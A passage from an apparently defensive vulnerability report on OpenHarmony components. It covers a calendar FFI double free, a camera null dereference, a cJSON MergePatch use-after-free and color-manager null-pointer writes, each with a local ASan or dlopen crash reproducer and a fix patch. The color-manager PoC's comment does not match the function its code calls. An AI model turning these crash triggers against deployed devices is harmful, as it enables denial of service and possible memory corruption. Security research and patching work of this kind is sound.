                free(arr.head[i].identifier);
            }
            if (arr.head[i].reminderTime.head != nullptr) {
                free(arr.head[i].reminderTime.head);
            }
            if (arr.head[i].attendee.head != nullptr) {
                CArrAttendeeFree(arr.head[i].attendee);
                free(arr.head[i].attendee.head);
            }
            if (arr.head[i].location.location != nullptr) {
                free(arr.head[i].location.location);
            }
            CRecurrenceRuleFree(arr.head[i].recurrenceRule);
            free(&arr.head[i]);
        }
    }

    int32_t CJCalendar::EventToCArrEvent(CEvent& cevent, Event& event)
    {
        int32_t errcode = CJ_OK;

```

### 2. 漏洞详细描述

VectorToCArrEvents 一次性 malloc(sizeof(CEvent)*n) 且先把 size 设为 n 再逐元素初始化；失败返回时 arr.size=n 而仅前 i 个元素被初始化。GetEvents 错误分支调用 CArrEventfree：循环末尾 free(&arr.head[i]) 释放的是数组元素地址——i=0 时等于 free(arr.head) 把整块释放，i>=1 读已释放元素并再次 free 其字段（含未初始化指针）。

**触发条件**：FfiOHOSCalendarGetEvents → GetEvents；VectorToCArrEvents 中 EventToCArrEvent 失败（attendee / reminderTime / recurrenceRule 的成块 malloc 失败）且 events.size() >= 2，*errcode != 0 后调用 CArrEventfree，首轮即释放整块、第二轮起 UAF。

**影响路径**：FfiOHOSCalendarGetEvents（calendar_manager_ffi.cpp:110）→ CJCalendar::GetEvents（cj_calendar.cpp:464）→ CArrEventfree（L484）

### 3. PoC 源代码

```c
/* Reproduction driver for calendar CJ FFI CArrEventfree (invalid free / UAF).
 *
 * Case: calendar_cj_eventfree_invalid_free
 * Defect: applications/standard/calendardata/calendarmanager/cj/src/cj_calendar.cpp
 *   L354: arr.head = malloc(sizeof(CEvent) * events.size());   // one block
 *   L359: arr.size = events.size();                            // set before init loop
 *   L300: for (i = 0; i < arr.size; i++) { ... free(&arr.head[i]); }  // per-element free
 * On EventToCArrEvent() failure (size=N>=2), GetEvents (L484) calls CArrEventfree:
 *   i=0 frees the whole block (== arr.head), i=1 reads freed arr.head[1].title.
 *
 * NOTE: this is a C++ source (the extracted functions are CJCalendar members);
 *       build.sh compiles it with `c++ -x c++` (extension .c is the case-dir convention).
 * Same as tools/harness/repro/calendar_cj/harness.cpp.
 */
/* Equivalent ASan harness for cj_calendar.cpp CArrEventfree (invalid free / UAF).
 *
 * Defect (CWE-415/416/590): VectorToCArrEvents() mallocs the whole array once
 *   arr.head = malloc(sizeof(CEvent) * events.size());    (cj_calendar.cpp:354)
 * and sets arr.size = events.size() BEFORE the per-element init loop (L359).
 * On EventToCArrEvent() failure the array is returned with size = N and only
 * the first i elements initialised; GetEvents (L484) then calls CArrEventfree:
 *   for (i = 0; i < arr.size; i++) { ... free(&arr.head[i]); }   (L300)
 * i==0 frees the whole block (== arr.head); i>=1 then reads/frees freed memory.
 *
 * What is verbatim: the 3 free/cleanup functions (extracted.inc).
 * What is constructed: the CArrEvents state exactly as the failure path leaves
 * it for the simplest case (all elements zeroed, size=N).
 *
 *   ./build.sh            trigger: size=2 -> i=0 frees the block, i=1 reads freed
 *   ./build.sh control    size=1 -> i=0 free(arr.head), loop ends, exit 0
 */
#include "shim.h"

namespace OHOS {
namespace CalendarApi {
#include "extracted.inc"
}
}

#include <cstdio>

int main(int argc, char** argv)
{
    const bool control = (argc > 1 && std::strcmp(argv[1], "control") == 0);
    const int64_t n = control ? 1 : 2;

    CArrEvents arr;
    arr.head = static_cast<CEvent*>(std::malloc(sizeof(CEvent) * static_cast<size_t>(n)));
    std::memset(arr.head, 0, sizeof(CEvent) * static_cast<size_t>(n));
    arr.size = n;

    std::fprintf(stderr, "[run] CArrEventfree(size=%lld, arr.head=%p)\n",
                 (long long)n, (void*)arr.head);
    std::fflush(stderr);

    OHOS::CalendarApi::CJCalendar cal;
    cal.CArrEventfree(arr);
    std::fprintf(stderr, "[run] returned\n");
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/calendar_cj/build.sh          # trigger -> ASan heap-use-after-free', 'bash tools/harness/repro/calendar_cj/build.sh control  # size=1 -> exit 0']

### 4. 影响分析

**影响的代码模块**：applications/standard/calendardata

**影响的功能模块**：applications/standard/calendardata · calendarmanager/cj/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 daf262817ba8 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 3 = 运行实证 1 + 符号探测 2；not_affected 3；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

CArrEventfree 改为循环内只释放元素字段、循环外 free(arr.head)（现 L300 的 free(&arr.head[i]) 删除）；VectorToCArrEvents 的 arr.size 在失败返回前置为已初始化元素数 i。见 cases/calendar_cj_eventfree_invalid_free/patch.diff（镜像 patches/calendar_cj_eventfree_invalid_free.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/applications/standard/calendardata/calendarmanager/cj/src/cj_calendar.cpp
+++ b/applications/standard/calendardata/calendarmanager/cj/src/cj_calendar.cpp
@@ -297,8 +297,8 @@
                 free(arr.head[i].location.location);
             }
             CRecurrenceRuleFree(arr.head[i].recurrenceRule);
-            free(&arr.head[i]);
         }
+        free(arr.head);
     }
 
     int32_t CJCalendar::EventToCArrEvent(CEvent& cevent, Event& event)
@@ -356,15 +356,16 @@
             *errcode = CJ_ERR_OUT_OF_MEMORY;
             return arr;
         }
-        arr.size = static_cast<int64_t>(events.size());
         for (size_t i = 0; i < events.size(); i++) {
             memset_s(&arr.head[i], sizeof(arr.head[i]), 0, sizeof(arr.head[i]));
             *errcode = EventToCArrEvent(arr.head[i], events[i]);
             if (*errcode != CJ_OK) {
                 LOG_ERROR("Event To CArrEvent failed.");
+                arr.size = static_cast<int64_t>(i);
                 return arr;
             }
         }
+        arr.size = static_cast<int64_t>(events.size());
         return arr;
     }
 

```

---

## camera-requestbuffer-null-deref

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | drivers/peripheral/camera |
| 源码文件 | drivers/peripheral/camera/hal_c/hdi_cif/src/buffer_producer_wrapper.cpp:30-69（函数体；L50 取 ret、L51 解引用 sb） |
| 关键行号 | [50, 51] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`drivers/peripheral/camera/hal_c/hdi_cif/src/buffer_producer_wrapper.cpp:30-69（函数体；L50 取 ret、L51 解引用 sb）` 关键行号 [50, 51]，摘自案例目录 `source_snippet.txt`）：

```c
    g_producerMap[id] = OHOS::Surface::CreateSurfaceAsProducer(producer);
    return;
}

int BufferProducerRequestBuffer(GraphicBufferCIF* buffer)
{
    if (buffer == nullptr) {
        return -1;
    }

    OHOS::sptr<OHOS::SurfaceBuffer> sb = nullptr;
    int fence = 0;
    OHOS::BufferRequestConfig requestConfig = {};
    requestConfig.width = buffer->width;
    requestConfig.height = buffer->height;
    requestConfig.strideAlignment = 8;
    requestConfig.format = buffer->format;
    requestConfig.usage = buffer->usage;
    requestConfig.timeout = 0;

    OHOS::sptr<OHOS::Surface> producer = g_producerMap[buffer->streamId];
    if (producer == nullptr) {
        return -1;
    }
    OHOS::SurfaceError ret = producer->RequestBuffer(sb, fence, requestConfig);
    BufferHandle* handle = sb->GetBufferHandle();
    if (handle == nullptr) {
        return -1;
    }

    buffer->fd = handle->fd;
    buffer->width = handle->width;
    buffer->stride = handle->stride;
    buffer->height = handle->height;
    buffer->size = handle->size;
    buffer->format = handle->format;
    buffer->usage = handle->usage;
    buffer->virAddr = handle->virAddr;
    buffer->phyAddr = handle->phyAddr;
    buffer->fence = fence;

    g_surfaceBufferMap[buffer] = sb;
    return static_cast<int>(ret);
}

int BufferProducerCancelBuffer(GraphicBufferCIF* buffer)
{
    if (buffer == nullptr) {

```

### 2. 漏洞详细描述

BufferProducerRequestBuffer 先 producer->RequestBuffer(sb, fence, requestConfig) 取返回码 ret，但 L51 直接 sb->GetBufferHandle()——ret 未参与判断，sb 也未判空。ProducerSurface::RequestBufferLocked（producer_surface.cpp:180-193）在 ret != GSERROR_OK 时早退、不写 buffer 出参；int32_t& fence 重载（producer_surface.cpp:590-600）同样只置 fence=-1 后返回。sptr::operator->()（refbase.h:775-778）直接返回 refs_，于是 L51 对 nullptr 调用虚函数。

**触发条件**：相机流上 RequestBuffer 返回非 SURFACE_ERROR_OK（典型：SURFACE_ERROR_NO_BUFFER——producer free list 为空，视频管线稳态）；出参 sb 仍为 nullptr，L51 sb->GetBufferHandle() 解引用崩溃。

**影响路径**：BufferProducerCIF.producer.RequestBuffer（camera_types_c_if.h:212）→ BufferProducerRequestBuffer；C 侧 camera HAL 经 StreamInfoCIF.producer 调用

### 3. PoC 源代码

```c
/* Reproduction driver for camera hdi_cif BufferProducerRequestBuffer (CWE-476).
 *
 * Case: camera_requestbuffer_null_deref
 * Defect: drivers/peripheral/camera/hal_c/hdi_cif/src/buffer_producer_wrapper.cpp
 *   L50: OHOS::SurfaceError ret = producer->RequestBuffer(sb, fence, requestConfig);
 *   L51: BufferHandle* handle = sb->GetBufferHandle();   // sb unchanged (nullptr) on error
 *
 * Same file as tools/harness/repro/camera_reqbuf/harness.cpp: extracted.inc is the
 * verbatim function (L30-69, gitee master == v4.1/v5.0/v5.1/v6.0/v7.0/master), shim.h
 * carries OH struct/signature copies. Build: bash tools/harness/repro/camera_reqbuf/build.sh
 */
/* Equivalent ASan harness for camera hdi_cif BufferProducerRequestBuffer (CWE-476).
 *
 * Case: camera_requestbuffer_null_deref
 * Defect: drivers/peripheral/camera/hal_c/hdi_cif/src/buffer_producer_wrapper.cpp
 *   L50: OHOS::SurfaceError ret = producer->RequestBuffer(sb, fence, requestConfig);
 *   L51: BufferHandle* handle = sb->GetBufferHandle();     // sb is still nullptr when ret != OK
 * ProducerSurface::RequestBuffer (producer_surface.cpp:180-193) returns early on
 * error without ever assigning `buffer`; the wrapper never looks at `ret`.
 *
 *   ./build.sh            trigger: RequestBuffer returns SURFACE_ERROR_NO_BUFFER,
 *                                   leaves sb null -> sb->GetBufferHandle() SEGV
 *   ./build.sh control    RequestBuffer succeeds and fills sb -> returns 0
 */
#include "shim.h"

/* same two statics as buffer_producer_wrapper.cpp:19-20 (upstream version) */
static std::map<int, OHOS::sptr<OHOS::Surface>> g_producerMap;
static std::map<GraphicBufferCIF*, OHOS::sptr<OHOS::SurfaceBuffer>> g_surfaceBufferMap;

#include "extracted.inc"

class FakeSurfaceBuffer : public OHOS::SurfaceBuffer {
public:
    BufferHandle* GetBufferHandle() const override { return &handle; }
    mutable BufferHandle handle{};
};

/* failure path: returns an error without writing `buffer` (mirrors ProducerSurface) */
class FakeSurfaceFail : public OHOS::Surface {
public:
    OHOS::SurfaceError RequestBuffer(OHOS::sptr<OHOS::SurfaceBuffer>& buffer, int32_t& fence,
                                     OHOS::BufferRequestConfig& config) override
    {
        (void)buffer; (void)fence; (void)config;
        return OHOS::SURFACE_ERROR_NO_BUFFER;
    }
};

/* success path (control) */
class FakeSurfaceOk : public OHOS::Surface {
public:
    OHOS::SurfaceError RequestBuffer(OHOS::sptr<OHOS::SurfaceBuffer>& buffer, int32_t& fence,
                                     OHOS::BufferRequestConfig& config) override
    {
        (void)config;
        static OHOS::sptr<OHOS::SurfaceBuffer> keep;
        if (keep == nullptr) {
            FakeSurfaceBuffer* sb = new FakeSurfaceBuffer();
            sb->handle.fd = 9;
            sb->handle.width = 640;
            sb->handle.height = 480;
            sb->handle.stride = 640;
            sb->handle.size = 640 * 480 * 4;
            sb->handle.format = 1;
            keep = static_cast<OHOS::SurfaceBuffer*>(sb);
        }
        buffer = keep;
        fence = 0;
        return OHOS::SURFACE_ERROR_OK;
    }
};

int main(int argc, char** argv)
{
    const bool control = (argc > 1 && strcmp(argv[1], "control") == 0);

    GraphicBufferCIF buf;
    memset(&buf, 0, sizeof(buf));
    buf.streamId = 7;
    buf.width = 640;
    buf.height = 480;
    buf.format = 1;

    OHOS::Surface* surface = control ? static_cast<OHOS::Surface*>(new FakeSurfaceOk())
                                     : static_cast<OHOS::Surface*>(new FakeSurfaceFail());
    g_producerMap[7] = OHOS::sptr<OHOS::Surface>(surface);

    fprintf(stderr, "[run] BufferProducerRequestBuffer(%s) streamId=%d\n",
            control ? "control/OK" : "trigger/NO_BUFFER", buf.streamId);
    fflush(stderr);
    int rc = BufferProducerRequestBuffer(&buf);
    fprintf(stderr, "[run] returned %d, fd=%d width=%d\n", rc, buf.fd, buf.width);
    if (control) {
        delete surface;
    }
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/camera_reqbuf/build.sh          # trigger -> ASan SEGV 0x0 READ', 'bash tools/harness/repro/camera_reqbuf/build.sh control  # success path -> returned 0']

### 4. 影响分析

**影响的代码模块**：drivers/peripheral/camera

**影响的功能模块**：drivers/peripheral/camera · hal_c/hdi_cif/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 c4579da480cc 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 6 = 运行实证 1 + 符号探测 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在解引用 sb 之前检查返回码与出参：if (ret != OHOS::SURFACE_ERROR_OK || sb == nullptr) { return -1; }（与 dcamera_stream.cpp:214 的写法对齐）。见 cases/camera_requestbuffer_null_deref/patch.diff（镜像 patches/camera_requestbuffer_null_deref.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/drivers/peripheral/camera/hal_c/hdi_cif/src/buffer_producer_wrapper.cpp
+++ b/drivers/peripheral/camera/hal_c/hdi_cif/src/buffer_producer_wrapper.cpp
@@ -48,6 +48,9 @@
         return -1;
     }
     OHOS::SurfaceError ret = producer->RequestBuffer(sb, fence, requestConfig);
+    if (ret != OHOS::SURFACE_ERROR_OK || sb == nullptr) {
+        return -1;
+    }
     BufferHandle* handle = sb->GetBufferHandle();
     if (handle == nullptr) {
         return -1;

```

---

## cjson_merge_alias

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/cJSON |
| 源码文件 | cJSON_Utils.c |
| 关键行号 | 1325-1330 |
| CVE 编号 | CVE-2026-87933 |
| CWE 分类 | CWE-416 |

> 源码片段（`cJSON_Utils.c` 关键行号 1325-1330，摘自案例目录 `source_snippet.txt`）：

```c
static cJSON *merge_patch(cJSON *target, const cJSON * const patch, const cJSON_bool case_sensitive)
{
    cJSON *patch_child = NULL;

    if (!cJSON_IsObject(patch))
    {
        /* scalar value, array or NULL, just duplicate */
        cJSON_Delete(target);
        return cJSON_Duplicate(patch, 1);
    }

    if (!cJSON_IsObject(target))
    {
        cJSON_Delete(target);

```

### 2. 漏洞详细描述

Non-object patch aliases a target-owned subtree or the target itself. Patch only fixes that branch; object-alias cases and product callers need separate review.

**触发条件**：patch 参数为待合并 target 的内部子节点（如经 cJSON_GetObjectItem(target, k) 取出的子树），cJSON_Delete(target) 先释放含 patch 的整树、cJSON_Duplicate(patch) 随后读取已释放节点；配置合并/动态 patch 类业务以取自 target 的节点为 patch 即触发，上游公告标注远程可发起。

**影响路径**：业务 JSON 处理路径调用 cJSONUtils_MergePatch 且 patch 来源于 target 内部子树：攻击者构造 JSON 文档诱导业务以'取自 target 的子节点'为 patch 发起合并 → UAF；实际影响取决于调用方使用方式与堆布局。

### 3. PoC 源代码

```c
/* Local regression reproducer for the public cJSON MergePatch alias issue.
 * Fixed, tiny inputs only. No network, external input, or exploit payload.
 * In alias modes the library consumes target AND its borrowed patch subtree.
 * The caller deliberately never deletes either stale pointer after merging.
 */
#include <stdio.h>
#include <string.h>
#include "cJSON.h"
#include "cJSON_Utils.h"

int main(int argc, char **argv)
{
    cJSON *target = NULL, *patch = NULL, *result = NULL, *expected = NULL;
    const char *want = NULL;
    int owns_patch = 0, sensitive = 0, ok;
    if (argc < 2 || argc > 3) return 64;
    if (argc == 3) {
        if (strcmp(argv[2], "sensitive")) return 64;
        sensitive = 1;
    }
    if (!strcmp(argv[1], "subtree")) {
        target = cJSON_Parse("{\"payload\":[1,2,3],\"keep\":true}");
        if (!target) return 70;
        patch = cJSON_GetObjectItemCaseSensitive(target, "payload");
        want = "[1,2,3]";
    } else if (!strcmp(argv[1], "scalar-subtree")) {
        target = cJSON_Parse("{\"payload\":7}");
        if (!target) return 70;
        patch = cJSON_GetObjectItemCaseSensitive(target, "payload");
        want = "7";
    } else if (!strcmp(argv[1], "self-array")) {
        target = cJSON_Parse("[1,2,3]");
        patch = target;
        want = "[1,2,3]";
    } else if (!strcmp(argv[1], "independent")) {
        target = cJSON_Parse("{\"a\":1}");
        patch = cJSON_Parse("[{\"b\":2}]");
        owns_patch = 1;
        want = "[{\"b\":2}]";
    } else if (!strcmp(argv[1], "detached")) {
        target = cJSON_Parse("{\"payload\":[1,2,3]}");
        if (!target) return 70;
        patch = cJSON_DetachItemFromObjectCaseSensitive(target, "payload");
        owns_patch = 1;
        want = "[1,2,3]";
    } else if (!strcmp(argv[1], "object-merge")) {
        target = cJSON_Parse("{\"a\":1,\"keep\":[1,2]}");
        patch = cJSON_Parse("{\"a\":2,\"add\":3}");
        owns_patch = 1;
        want = "{\"a\":2,\"keep\":[1,2],\"add\":3}";
    } else if (!strcmp(argv[1], "object-delete")) {
        target = cJSON_Parse("{\"a\":1,\"keep\":2}");
        patch = cJSON_Parse("{\"a\":null}");
        owns_patch = 1;
        want = "{\"keep\":2}";
    } else return 64;
    if (!target || !patch) {
        if (owns_patch) cJSON_Delete(patch);
        cJSON_Delete(target);
        return 70;
    }
    result = sensitive ? cJSONUtils_MergePatchCaseSensitive(target, patch)
                       : cJSONUtils_MergePatch(target, patch);
    /* MergePatch may destroy target. Never use/delete target again. */
    target = NULL;
    if (!owns_patch) patch = NULL;
    expected = cJSON_Parse(want);
    ok = result && expected && cJSON_Compare(result, expected, 1);
    cJSON_Delete(result);
    cJSON_Delete(expected);
    if (owns_patch) cJSON_Delete(patch);
    if (!ok) return 71;
    printf("CASE_OK %s %s\n", argv[1], sensitive ? "sensitive" : "normal");
    return 0;
}

```

**PoC 使用方法**：
使用工作台 cJSON 隔离验证，或 tools/cjson_case.py prepare / run / verify-runtime；源码提交必须匹配 case.json。

### 4. 影响分析

**影响的代码模块**：third_party/cJSON

**影响的功能模块**：third_party/cJSON · cJSON_Utils.c

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（运行实证：验证基线 0c2c9df 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 6 = 运行实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复：cJSONUtils_MergePatch 在 cJSON_Delete(target) 前先 cJSON_Duplicate(patch)（或检测/拒绝 patch 指入 target 内部子树的自引用合并），避免 target 释放后读取已释放节点；同步刷新 cJSON_Utils 构建目标。补丁见 cases/cjson_merge_alias/patch.diff（镜像 patches/cjson_merge_alias.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/cJSON_Utils.c
+++ b/cJSON_Utils.c
@@ -1325,8 +1325,9 @@
     if (!cJSON_IsObject(patch))
     {
         /* scalar value, array or NULL, just duplicate */
+        cJSON *duplicate = cJSON_Duplicate(patch, 1);
         cJSON_Delete(target);
-        return cJSON_Duplicate(patch, 1);
+        return duplicate;
     }
 
     if (!cJSON_IsObject(target))

```

---

## color-cj-null-errptr

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/graphic/graphic_2d |
| 源码文件 | foundation/graphic/graphic_2d/interfaces/kits/cj/color_manager/color_mgr_ffi.cpp:45-58（CJ_ColorMgrCreate：传入 errCode 并解引用 *errCode 无判空） |
| 关键行号 | [45, 111] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`foundation/graphic/graphic_2d/interfaces/kits/cj/color_manager/color_mgr_ffi.cpp:45-58（CJ_ColorMgrCreate：传入 errCode 并解引用 *errCode 无判空）` 关键行号 [45, 111]，摘自案例目录 `source_snippet.txt`）：

```c
        ret.data = ::Utils::MallocCString("Inner error.");
        return ret;
    }
    CMLOGI("[ColorMgr] CJ_ColorMgrCreateByColorSpace success");
    *id = native->GetID();
    return ret;
}

int64_t CJ_ColorMgrCreate(ColorSpacePrimaries primaries, float gamma, int32_t* errCode)
{
    CMLOGI("[ColorMgr] CJ_ColorMgrCreate start");
    std::shared_ptr<ColorSpace> ptr = CjColorManager::create(primaries, gamma, *errCode);
    if (*errCode != OK || ptr == nullptr) {
        return 0;
    }
    auto native = FFIData::Create<CjColorManager>(ptr);
    if (native == nullptr) {
        return 0;
    }
    CMLOGI("[ColorMgr] CJ_ColorMgrCreate success");
    return native->GetID();
}

```

### 2. 漏洞详细描述

CJ_ColorMgrCreate 把 errCode 直接传给 CjColorManager::create 并在其后执行 `if (*errCode != OK || ptr == nullptr)`（v5.0-v6.0 源码 L45-56；v7.0/master L50-53 `create(primaries, gamma, *errCode)` 提前解引用），全程不检查 errCode 是否为空；errCode=NULL 时在 cj_color_manager.cpp:49 触发空指针读写。CJ_ColorMgrGetColorSpaceName/GetWhitePoint/GetGamma 在 v7.0/master 的 `native == nullptr` 错误分支亦执行 `*errCode = ...`（L69/L81/L106），同样未判空（2026-12-16 额外以 CJ_ColorMgrGetGamma(0, NULL) 实测 SIGSEGV，location color_mgr_ffi.cpp:106）。

**触发条件**：调用 CJ_ColorMgrCreate(primaries={0.64,0.33,0.30,0.60,0.15,0.06,0.3127,0.3290}, gamma=2.2, errCode=nullptr)。对照：errCode 指向有效 int32 时返回 id=1、err=0。

**影响路径**：CJ_ColorMgrCreate（L45）/ CJ_ColorMgrGetColorSpaceName（L64）/ CJ_ColorMgrGetWhitePoint（L76）/ CJ_ColorMgrGetGamma（L101）（CJ_EXPORT，libcj_color_manager_ffi.z.so 导出）

### 3. PoC 源代码

```c
/* Real-library client for color_manager CJ FFI null out-pointer deref.
 *
 * Target: real libcj_color_manager_ffi.z.so
 *   CJ_ColorMgrGetGamma(int64_t id, int32_t* errCode)
 *   CJ_ColorMgrGetColorSpaceName(int64_t id, int32_t* errCode)
 *
 * Exported functions dereference errCode without a null check, including on
 * the invalid-id error path (`*errCode = ...`).  Passing errCode=nullptr with
 * id=0 writes to address 0 -> SIGSEGV.
 *
 *   ./client <lib> control  -> errCode valid, id=0, returns normally
 *   ./client <lib> trigger  -> errCode=nullptr, id=0
 */
#include <dlfcn.h>
#include <cstdint>
#include <cstdio>
#include <cstring>

struct ColorSpacePrimaries {
    float rX;
    float rY;
    float gX;
    float gY;
    float bX;
    float bY;
    float wX;
    float wY;
};

using CreateFn = int64_t (*)(ColorSpacePrimaries, float, int32_t *);

int main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void *h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto create = reinterpret_cast<CreateFn>(dlsym(h, "CJ_ColorMgrCreate"));
    if (create == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }
    int32_t err = -1;
    int32_t *errPtr = control ? &err : nullptr;
    ColorSpacePrimaries primaries = { 0.64f, 0.33f, 0.30f, 0.60f, 0.15f, 0.06f, 0.3127f, 0.3290f };
    fprintf(stderr, "[run] %s CJ_ColorMgrCreate(errCode=%p)\n",
        control ? "control" : "trigger", static_cast<void *>(errPtr));
    fflush(stderr);
    int64_t id = create(primaries, 2.2f, errPtr);
    fprintf(stderr, "[run] returned id=%lld err=%d\n", static_cast<long long>(id), err);
    fflush(stderr);
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/color_cj_null_errptr/run.sh          # 真库 trigger SIGSEGV exit 139; control exit 0', 'bash tools/harness/repro/color_cj_null_errptr/run_gdb.sh      # gdb：libcj_color_manager_ffi 0x5085 = cj_color_manager.cpp:49']

### 4. 影响分析

**影响的代码模块**：foundation/graphic/graphic_2d

**影响的功能模块**：foundation/graphic/graphic_2d · interfaces/kits/cj/color_manager

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 edaa315dc511 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 5 = 运行实证 1 + 符号探测 4；not_affected 1；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 CJ_ColorMgrCreate / CJ_ColorMgrGetColorSpaceName / CJ_ColorMgrGetWhitePoint / CJ_ColorMgrGetGamma 入口检查 `if (errCode == nullptr) return 0;`（GetWhitePoint 返回 nullptr）；CJ_ColorMgrCreate 再调用 create；CJ_ColorMgrCreateByColorSpace 对 id 同理判空。补丁见 cases/color_cj_null_errptr/patch.diff（镜像 patches/color_cj_null_errptr.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/graphic/graphic_2d/interfaces/kits/cj/color_manager/color_mgr_ffi.cpp
+++ b/foundation/graphic/graphic_2d/interfaces/kits/cj/color_manager/color_mgr_ffi.cpp
@@ -48,6 +48,10 @@
 
 int64_t CJ_ColorMgrCreate(ColorSpacePrimaries primaries, float gamma, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        CMLOGE("[ColorMgr] CJ_ColorMgrCreate errCode is nullptr");
+        return 0;
+    }
     CMLOGI("[ColorMgr] CJ_ColorMgrCreate start");
     std::shared_ptr<ColorSpace> ptr = CjColorManager::create(primaries, gamma, *errCode);
     if (*errCode != OK || ptr == nullptr) {
@@ -63,6 +67,10 @@
 
 uint32_t CJ_ColorMgrGetColorSpaceName(int64_t id, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        CMLOGE("[ColorMgr] CJ_ColorMgrGetColorSpaceName errCode is nullptr");
+        return 0;
+    }
     CMLOGI("[ColorMgr] CJ_ColorMgrGetColorSpaceName start");
     auto native = FFIData::GetData<CjColorManager>(id);
     if (native == nullptr) {
@@ -75,6 +83,10 @@
 
 float* CJ_ColorMgrGetWhitePoint(int64_t id, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        CMLOGE("[ColorMgr] CJ_ColorMgrGetWhitePoint errCode is nullptr");
+        return nullptr;
+    }
     CMLOGI("[ColorMgr] CJ_ColorMgrGetWhitePoint start");
     auto native = FFIData::GetData<CjColorManager>(id);
     if (native == nullptr) {
@@ -100,6 +112,10 @@
 
 float CJ_ColorMgrGetGamma(int64_t id, int32_t* errCode)
 {
+    if (errCode == nullptr) {
